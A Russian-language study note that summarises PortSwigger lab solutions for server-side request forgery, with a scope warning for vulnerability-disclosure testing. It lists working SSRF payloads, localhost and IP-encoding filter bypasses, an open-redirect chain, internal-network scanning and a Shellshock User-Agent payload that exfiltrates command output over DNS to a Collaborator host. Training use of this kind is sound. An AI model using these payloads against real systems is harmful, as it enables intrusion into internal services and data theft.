---
tags: [portswigger, ssrf]
status: reference
note: reference-разбор (не verified-live) — сверить при запуске лаб
updated: 2026-10-27
---

# SSRF — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🛰️ SSRF (+ blind / second-order)|чеклист SSRF]].

## Basic
**SSRF against local server** — stock-check шлёт `stockApi=http://stock.weliketoshop.net:8080/...` → заменить на `http://localhost/admin` → далее `http://localhost/admin/delete?username=carlos`.
**SSRF against another back-end system** — `stockApi=http://192.168.0.X:8080/admin` → перебрать последний октет (1-255) скриптом → найти админку → удалить юзера.

## Фильтры-обходы
**Blacklist-based filter** — блок `localhost`/`127.0.0.1`: обойти `http://127.1`, `http://2130706433` (decimal), `http://0177.0.0.1` (octal), двойной URL-энкод буквы в `admin` (`a`→`%2561`), смесь регистра `localhost`→`localhost.`.
**Whitelist-based filter** — allowlist по `stock.weliketoshop.net`: встроить через `@` (`http://stock.weliketoshop.net@evil`/`...@localhost`), `#`-фрагмент, `localhost%23.stock...`, или поддомен-трюк; embedded-creds обход.
**Filter bypass via open redirect** — allowlist строгий: найти open-redirect на разрешённом хосте (`/product/nextProduct?path=http://192.168.0.12:8080/admin...`) и указать на него → редирект унесёт на internal.

## Blind
**Blind SSRF out-of-band** — referer-заголовок парсится сервером → подставить **Burp Collaborator** URL в `Referer` → DNS/HTTP-хит подтверждает blind SSRF.
**Blind SSRF Shellshock (expert)** — через Collaborator-домен в `Referer` + Shellshock-payload в `User-Agent` (`() { :; }; /usr/bin/nslookup $(...).collab`) → эксфил имени ОС из internal-хоста (перебор internal IP).

> [!warning] VDP: cloud-metadata (`169.254.169.254`) = high; blind подтверждать **только OOB** (свой сервер/Collaborator); без тяжёлого скана внутренней сети.
